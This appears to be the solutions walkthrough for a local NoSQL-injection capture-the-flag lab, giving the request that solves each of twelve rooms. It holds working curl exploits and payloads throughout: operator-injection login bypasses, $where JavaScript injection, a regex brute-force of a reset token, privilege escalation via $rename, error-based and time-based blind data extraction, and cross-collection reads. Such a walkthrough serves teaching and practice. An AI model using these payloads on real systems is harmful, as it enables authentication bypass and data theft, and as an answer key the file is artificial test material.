# Solutions · NoSQL injection (Sawhorse)

Spoilers. Flags are random for every new container, so this file shows the request that gets
each one. `tests/solve.py` does the same over HTTP.

App: `http://127.0.0.1:8380`

Run this once, from the repository root. It moves to a scratch folder, where the cookie files
of the later steps are written.

```bash
REPO=$PWD
B=http://127.0.0.1:8380
cd "$(mktemp -d)"
j() { curl -s "$B$1" -H 'Content-Type: application/json' "${@:2}"; }
flag() { grep -o 'FLAG{[^}]*}'; }
```

`j PATH` plus any curl options sends JSON to an endpoint. `flag` keeps the flag of whatever
is piped into it.

| # | Room | What reaches the database | What gets in |
|---|------|---------------------------|--------------|
| 1 | The back room | `{category: <from the address>}` | `category[$ne]=x` |
| 2 | The front desk | `{username, password}` from a form | `password[$ne]=x` |
| 3 | Who has it? | `$where: "this.tool == '…'"` | `x' \|\| '1'=='1` |
| 4 | The keyholder's hook | `{member, pin}` from JSON | `$ne` for the PIN, `$nin` for the names already seen |
| 5 | No dollar signs | the same, after a check for `$` in the text | `\u0024ne` |
| 6 | Locker 1 | a filter written as JSON text | `"pin"` a second time, and `$comment` |
| 7 | A link nobody emailed you | `{reset_token: <from the address>}` | `token[$regex]=^…`, twenty times |
| 8 | Promote yourself | the patch, as the update | `$rename` (or `$min`) instead of `$set` |
| 9 | The padlock code | the filter, with errors shown | `$toInt` on the hidden field |
| 10 | Next door | the pipeline | `$unionWith` |
| 11 | Nothing to see | `$where: "this.number == '…'"`, no output | `sleep()` behind a question |
| 12 | The committee room | the whole body, as the filter | `$ne`, then `$where` to read a field nobody mentioned |

---

## 1 · The back room

```bash
curl -s -G "$B/catalogue" --data-urlencode 'category[$ne]=x' | flag
```

PHP turns `category[$ne]=x` into `['$ne' => 'x']`, and the filter becomes
`{category: {$ne: "x"}}`: every shelf, including the one no button leads to. `[$regex]=^back`,
`[$gt]=` and `[$exists]=1` do the same.

## 2 · The front desk

```bash
curl -s -L -c /dev/null "$B/desk" -d 'username=odile' -d 'password[$ne]=x' | flag
```

`{username: "odile", password: {$ne: "x"}}`. The password is compared by the database, so
a condition is as good as the password. `[$gt]=`, `[$regex]=.*`, `[$exists]=1`,
`[$nin][]=x`, `[$not][$eq]=x` and `[$type]=string` all pass.

## 3 · Who has it?

```bash
curl -s -G "$B/ledger" --data-urlencode "tool=x' || '1'=='1" | flag
```

The code is pasted into `this.tool == '…'`, a line of JavaScript that runs on every loan.
A lone `'` gives a 500. `x'; return true; var z='` also works; `//` does not, because it
comments out what MongoDB adds after the line.

## 4 · The keyholder's hook

```bash
j /api/keys/open -d '{"member": {"$nin": []}, "pin": {"$ne": null}}'
j /api/keys/open -d '{"member": {"$nin": ["probationer"]}, "pin": {"$ne": null}}'
j /api/keys/open -d '{"member": {"$nin": ["probationer", "bex", "ines", "tobias"]}, "pin": {"$ne": null}}' | flag
```

The cabinet opens the first hook that matches, so every request leaves out the members
already seen. Brackets do nothing here (415): the endpoint only reads JSON, and JSON carries
the object as it is.

## 5 · No dollar signs

```bash
j /api/workshop/unlock -c door.txt -d '{"member": "hollis", "code": {"\u0024ne": null}}'
curl -s -b door.txt "$B/workshop" | flag
```

The guard searches the text of the request for `$`. The JSON parser runs afterwards and
turns `\u0024` into the dollar sign the guard was looking for.

## 6 · Locker 1

```bash
curl -s "$B/kiosk" -d 'card=SH-0007' --data-urlencode 'pin=","pin":{"$ne":""},"$comment":"' | flag
```

The kiosk writes `{"card":"SH-0007","pin":"` + PIN + `"}` and reads it back as JSON. With
this PIN the text is `{"card":"SH-0007","pin":"","pin":{"$ne":""},"$comment":""}`: the second
`pin` replaces the first, and `$comment` takes the quote that is left over. A lone `"` as
the PIN shows the JSON error.

## 7 · A link nobody emailed you

```bash
curl -s -o /dev/null "$B/treasurer/forgot" -d 'username=wren'
valid() { [ "$(curl -s -o /dev/null -w '%{http_code}' -G "$B/treasurer/reset" --data-urlencode "token[\$regex]=^$1")" = 200 ]; }
T=''
for i in $(seq 20); do for c in 0 1 2 3 4 5 6 7 8 9 a b c d e f; do if valid "$T$c"; then T="$T$c"; break; fi; done; done
echo "$T"
curl -s -o /dev/null "$B/treasurer/reset" -d "token=$T" -d 'password=Sunday-2026x'
curl -s -L -c /dev/null "$B/treasurer" -d 'username=wren' -d 'password=Sunday-2026x' | flag
```

The sign-in hashes and compares in PHP, and saving a new passphrase wants the token as
twenty characters of text. The page in between, the one the emailed link opens, only looks
the token up, and it takes it as it comes: `token[$regex]=^3f` is valid (200) or not (404).
About 170 requests.

## 8 · Promote yourself

```bash
curl -s -o /dev/null -c card.txt "$B/card" -d "username=me$RANDOM" -d 'password=Sunday-2026x'
j /api/card -b card.txt -X PATCH -d '{"$set": {"phone": "committee"}}'
j /api/card -b card.txt -X PATCH -d '{"$rename": {"phone": "role"}}'
curl -s -b card.txt "$B/card" | flag
```

The endpoint applies the patch as the update document and only checks what is inside `$set`.
`$rename` moves a value the member may write into the field they may not. In one request:
`{"$min": {"role": "committee"}}`, because "committee" sorts before "member".

## 9 · The padlock code

```bash
j /api/stock/search -d '{"filter": {"$where": "throw new Error(JSON.stringify(this))"}}'
j /api/stock/search -d '{"filter": {"$expr": {"$toInt": "$padlock"}}}' | flag
```

The endpoint returns the database's error as it is. The first request fails on purpose with
a whole record in the message, which is how the name `padlock` turns up. The second turns
every padlock code into a number: all of them are digits except one, and the error quotes
the one that is not.

## 10 · Next door

```bash
j /api/reports/run -d '{"pipeline": [{"$unionWith": "safe"}]}' | flag
```

`$unionWith` appends the documents of another collection of the same database. So does
`[{"$limit": 1}, {"$lookup": {"from": "safe", "pipeline": [], "as": "s"}}]`. `$out` and
`$merge` are refused.

## 11 · Nothing to see

```bash
python3 "$REPO/labs/nosql-injection/scripts/read.py" newsletter 'this.door_code'
```

The number goes into `this.number == '…'`, as in the ledger, but the page never shows what
it found. The script sends `M-0001' && (QUESTION) && sleep(400) && '1'=='1` and watches the
clock: slow means yes. It asks for the length, then for each character whether its code is
above a number, halving the range. One question by hand:

```bash
time curl -s -o /dev/null "$B/newsletter" --data-urlencode "number=M-0001' && this.door_code.length > 10 && sleep(1000) && '1'=='1"
```

## 12 · The committee room

```bash
python3 "$REPO/labs/nosql-injection/scripts/read.py" committee "Object.keys(this).join(',')"
WORD=$(python3 "$REPO/labs/nosql-injection/scripts/read.py" committee 'this.spare_words[0]')
j /api/committee/login -c room.txt -d '{"username": "rowan", "password": {"$ne": null}}'
j /api/committee/verify -b room.txt -c room.txt -d "{\"word\": \"$WORD\"}"
curl -s -b room.txt "$B/committee" | flag
```

Step one takes `{"$ne": null}`. Step two compares the spare word in PHP, so it needs a real
one. The sign-in passes the whole body to the database as the filter, which means a key of
ours travels with it: with `"$where": "…"` added, the sign-in answers 200 or 401 to any
question about the chair's record. The first question is which fields the record has
(`spare_words` is the one the site never mentions), the second what its first value is.
